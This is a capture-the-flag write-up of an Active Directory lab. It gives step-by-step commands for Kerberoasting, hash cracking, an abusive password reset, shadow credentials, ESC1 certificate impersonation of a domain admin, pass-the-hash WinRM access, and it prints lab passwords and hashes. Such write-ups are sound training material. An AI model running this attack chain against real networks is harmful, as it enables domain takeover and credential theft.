# HackSmarter AD Lab

## Initial Enumeration

The scan gives us an overview of the exposed services, and the LDAP query confirms that the host belongs to an Active Directory domain. With the domain identified, we can collect directory data and look for useful relationships.

```bash
nmap -sV -O -sS 10.1.119.153
```

![nmap_scan](nmap_scan.png)

```bash
ldapsearch -x -H ldap://10.1.119.153 -s base
```

![ldap_search](ldap_search.png)

## BloodHound Collection

This collection gives us a view of domain users, groups, and their relationships. We can use those findings to decide which accounts and permissions are worth examining next.

```bash
bloodhound-python -d hacksmarter.local -u faraday -p hacksmarter123' -dc DC01.hacksmarter.local -ns 10.1.119.153 -c All
```

![bloodhound](bloodhound.png)

## Kerberoasting

Now, we will check for kerberoastable accounts using impacket.

```bash
impacket-GetUserSPNs \
'hacksmarter.local/faraday' \
-dc-ip 10.1.119.153 \
-request
```

![kerberoasting](kerberoasting.png)

Now we have found a user alt.sec and obtained its hash, lets crack it

```bash
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt hash1.txt
```

![cracking_hash](cracking_hash.png)

## User Enumeration

The user list helps us understand which accounts are present in the domain and gives us more context for the BloodHound relationships.

```bash
nxc smb 10.1.119.153 -u faraday -p 'hacksmarter123' --users
```

![smb_shares_listing](smb_shares_listing.png)

## BloodHound Findings

From Bloodhound, we find that alt.svc has GenericaAll rights on Yorinobu user, so we can try several attacks like password change etc.

![bloodhound_reln_1](bloodhound_reln_1.png)

![bloodhound_reln_2](bloodhound_reln_2.png)

## GenericAll on Yorinobu

First lets try changing the password of Yorinobu user abusing the GenericAll rights

```bash
bloodyAD --host 10.1.119.153 -d hacksmarter.local -u alt.svc -p 'babygirl1' set password yorinobu 'P@ssword123’
```

![password_change](password_change.png)

As we can see, we have successfully changes the password so lets open a remote shell using the creds

```bash
evil-winrm -i 10.1.119.153 -u 'yorinobu' -p 'P@ssword123’
```

![yorinobu_evilwinrm](yorinobu_evilwinrm.png)

## Enumerating Yorinobu's Writable Attributes

Now that we can authenticate as Yorinobu, we check which directory attributes the account can modify. The results may reveal another account or permission worth following up.

```bash
bloodyAD --host 10.1.119.153 \
-d hacksmarter.local \
-u yorinobu \
-p 'P@ssword123' \
get writable --detail
```

![yorinobu_perm](yorinobu_perm.png)

Notice that Yorninobu has msDS-KeyCredentialLink attribute set to 'WRITE' for the Soulkiller.svc

## Shadow Credentials Attack

The writable-attribute results point us toward Soulkiller.svc. We use that lead to obtain a credential for the service account, then authenticate with it before checking what the account can access.

```bash
python3 [pywhisker.py](http://pywhisker.py/) -d "hacksmarter.local" -u "yorinobu" -p "P@ssword123" --target "Soulkiller.svc" --action "add" --dc-ip "10.1.119.153"
```

![shadowcreds-1](shadowcreds-1.png)

```bash
certipy-ad auth \
-pfx 4zAzfOaE.pfx \
-password 'kwlbApZMcwBxMhSRJ0c0' \
-dc-ip 10.1.119.153 \
-username Soulkiller.svc \
-domain hacksmarter.local
```

![shadowcreds-2](shadowcreds-2.png)

## AD CS Enumeration

Soulkiller.svc's description suggests that certificate services may be relevant. We enumerate the certificate configuration and review the reported template settings to see whether they expose a further path in this lab.

![soulkiller_descr](soulkiller_descr.png)

Now we find if any vulnerable templates are there and we can perform any certificate attack

```bash
certipy-ad find -u 'Soulkiller.svc@hacksmarter.local' -hashes 'aad3b435b51404eeaad3b435b51404ee:f4ab68f27303bcb4024650d8fc5f973a' -dc-ip 10.1.119.153  -vulnerable
```

![certipy_find_vuln](certipy_find_vuln.png)

### Certificate Authority and Template Details

The output shows that the AI_Takeover template allows client authentication and an enrollee-supplied subject, and identifies Soulkiller.svc as eligible to enroll. Certipy flags this configuration as ESC1; next, we collect the domain SID needed for the certificate request.

```text
Certificate Authorities
0
CA Name                             : hacksmarter-DC01-CA
DNS Name                            : DC01.hacksmarter.local
Certificate Subject                 : CN=hacksmarter-DC01-CA, DC=hacksmarter, DC=local
Certificate Serial Number           : 1DBC9F9ECF287FB04FDE66106578611F
Certificate Validity Start          : 2025-09-21 15:32:14+00:00
Certificate Validity End            : 2030-09-21 15:42:14+00:00
Web Enrollment
HTTP
Enabled                         : False
HTTPS
Enabled                         : False
User Specified SAN                  : Disabled
Request Disposition                 : Issue
Enforce Encryption for Requests     : Enabled
Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
Permissions
Owner                             : HACKSMARTER.LOCAL\Administrators
Access Rights
ManageCa                        : HACKSMARTER.LOCAL\Administrators
HACKSMARTER.LOCAL\Domain Admins
HACKSMARTER.LOCAL\Enterprise Admins
ManageCertificates              : HACKSMARTER.LOCAL\Administrators
HACKSMARTER.LOCAL\Domain Admins
HACKSMARTER.LOCAL\Enterprise Admins
Enroll                          : HACKSMARTER.LOCAL\Authenticated Users
Certificate Templates
0
Template Name                       : AI_Takeover
Display Name                        : AI_Takeover
Certificate Authorities             : hacksmarter-DC01-CA
Enabled                             : True
Client Authentication               : True
Enrollment Agent                    : False
Any Purpose                         : False
Enrollee Supplies Subject           : True
Certificate Name Flag               : EnrolleeSuppliesSubject
Enrollment Flag                     : IncludeSymmetricAlgorithms
PublishToDs
Private Key Flag                    : ExportableKey
Extended Key Usage                  : Client Authentication
Secure Email
Encrypting File System
Requires Manager Approval           : False
Requires Key Archival               : False
Authorized Signatures Required      : 0
Schema Version                      : 2
Validity Period                     : 1 year
Renewal Period                      : 6 weeks
Minimum RSA Key Length              : 2048
Template Created                    : 2025-09-21T16:16:36+00:00
Template Last Modified              : 2025-09-21T16:16:36+00:00
Permissions
Enrollment Permissions
Enrollment Rights               : HACKSMARTER.LOCAL\Soulkiller.svc
HACKSMARTER.LOCAL\Domain Admins
HACKSMARTER.LOCAL\Enterprise Admins
Object Control Permissions
Owner                           : HACKSMARTER.LOCAL\Administrator
Full Control Principals         : HACKSMARTER.LOCAL\Domain Admins
HACKSMARTER.LOCAL\Enterprise Admins
Write Owner Principals          : HACKSMARTER.LOCAL\Domain Admins
HACKSMARTER.LOCAL\Enterprise Admins
Write Dacl Principals           : HACKSMARTER.LOCAL\Domain Admins
HACKSMARTER.LOCAL\Enterprise Admins
Write Property Enroll           : HACKSMARTER.LOCAL\Domain Admins
HACKSMARTER.LOCAL\Enterprise Admins
[+] User Enrollable Principals      : HACKSMARTER.LOCAL\Soulkiller.svc
[!] Vulnerabilities
ESC1                              : Enrollee supplies subject and template allows client authentication.
```

## Domain SID Enumeration

The lookup returns the domain SID, which we need for the certificate request that follows. We record it here so the next step can test the finding from the template enumeration.

```bash
impacket-lookupsid 'hacksmarter.local/yorinobu:P@ssword123'@10.1.119.153
```

![sidlookup](sidlookup.png)

```text
Domain-ID:S-1-5-21-3154413470-3340737026-2748725799
```

## ESC1 Certificate Request for Administrator

We first test the certificate path using the Administrator identity.

```bash
certipy-ad req -u Soulkiller.svc -hashes 'aad3b435b51404eeaad3b435b51404ee:f4ab68f27303bcb4024650d8fc5f973a' -dc-ip 10.1.119.153 -target 10.1.119.153 -ca hacksmarter-DC01-CA -template AI_Takeover -upn 'administrator@hacksmarter.local' -sid S-1-5-21-3154413470-3340737026-2748725799-500
```

![admin_esc1_1](admin_esc1_1.png)

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.119.153
```

![admin_esc1_2](admin_esc1_2.png)

The Administrator authentication attempt was unsuccessful. Rather than treating the first result as the end of the lead, we use the BloodHound data to identify another domain administrator and test that account.

## ESC1 Certificate Request for the_emperor

BloodHound shows that the_emperor is also a member of Domain Admins. We apply the same certificate check to this account and use the returned credential to verify the result.

![bloodhound_domainadm](bloodhound_domainadm.png)

```bash
certipy-ad req -u Soulkiller.svc -hashes 'aad3b435b51404eeaad3b435b51404ee:f4ab68f27303bcb4024650d8fc5f973a' -dc-ip 10.1.119.153 -target 10.1.119.153 -ca hacksmarter-DC01-CA -template AI_Takeover -upn 'the_emperor@hacksmarter.local' -sid S-1-5-21-3154413470-3340737026-2748725799-1601
```

![emperor_esc1](emperor_esc1.png)

The request returns a hash for the_emperor, giving us a credential to validate in the final access check.

## WinRM Access and Flag

We use the recovered credential to check remote access to the lab host. After connecting, we confirm the result by locating the root flag.

```bash
evil-winrm -i 10.1.119.153 -u 'the_emperor' -H 'd87640b0d83dc7f90f5f30bd6789b133'
```

We can also access the Administrator folder, where we find the root flag and confirm completion of the lab.

![emperor_evil_winrm](emperor_evil_winrm.png)
